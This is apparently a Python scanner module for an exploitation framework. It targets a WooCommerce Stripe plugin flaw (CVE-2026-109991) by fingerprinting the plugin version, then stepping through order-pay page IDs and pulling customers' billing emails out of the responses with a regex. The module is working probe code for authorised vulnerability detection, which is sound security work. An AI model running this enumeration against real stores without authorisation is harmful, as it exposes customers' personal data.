#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""FunnelKit Stripe WooCommerce < 1.16.0 billing disclosure (CVE-2026-109991)."""

from __future__ import annotations

import re

from kittysploit import *
from lib.protocols.http.http_client import Http_client
from lib.protocols.http.wordpress import Wordpress

_README = "/wp-content/plugins/funnelkit-stripe-woo-payment-gateway/readme.txt"


class Module(Scanner, Http_client):
    __info__ = {
        "name": "FunnelKit Stripe WooCommerce CVE-2026-109991 data exposure detect",
        "description": (
            "Detects CVE-2026-109991: vulnerable plugin version and "
            "checkout/order-pay exposes current_user_billing_for_order email."
        ),
        "author": ["KittySploit Team"],
        "severity": "high",
        "cve": "CVE-2026-109991",
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-109991"],
        "tags": ["web", "scanner", "wordpress", "woocommerce", "cve-2026-109991"],
        "agent": {
            "risk": "active",
            "effects": ["network_probe"],
            "expected_requests": 8,
            "reversible": True,
            "approval_required": True,
            "produces": ["risk_signals"],
        },
    }

    def _plugin_version(self) -> str | None:
        r = self.http_request("GET", _README, allow_redirects=False)
        if not r or int(r.status_code or 0) != 200:
            return None
        m = re.search(r"(?i)Stable tag:\s*([0-9.]+)", r.text or "")
        return m.group(1) if m else None

    def _latest_post_id(self) -> int | None:
        r = self.http_request(
            "GET",
            "/wp-json/wp/v2/posts?per_page=1&orderby=id&order=desc&_fields=id",
            allow_redirects=False,
        )
        if not r or int(r.status_code or 0) != 200:
            return None
        m = re.search(r'"id"\s*:\s*(\d+)', r.text or "")
        return int(m.group(1)) if m else None

    def run(self):
        version = self._plugin_version()
        if not version:
            return False
        if Wordpress.wp_version_to_tuple(version) >= Wordpress.wp_version_to_tuple("1.16.0"):
            return False
        post_id = self._latest_post_id()
        if post_id is None:
            return False
        email_re = re.compile(
            r'"current_user_billing_for_order":\{[^}]*"email":"([^"]+)"'
        )
        for offset in range(6):
            oid = max(1, post_id - offset)
            r = self.http_request(
                "GET",
                f"/checkout/order-pay/{oid}/?pay_for_order=true",
                allow_redirects=True,
            )
            if not r or int(r.status_code or 0) != 200:
                continue
            body = r.text or ""
            if "current_user_billing_for_order" not in body:
                continue
            if email_re.search(body):
                self.set_info(
                    severity="high",
                    cve="CVE-2026-109991",
                    reason=f"FunnelKit {version} leaks billing email on order-pay/{oid}",
                    confidence="high",
                )
                return True
        return False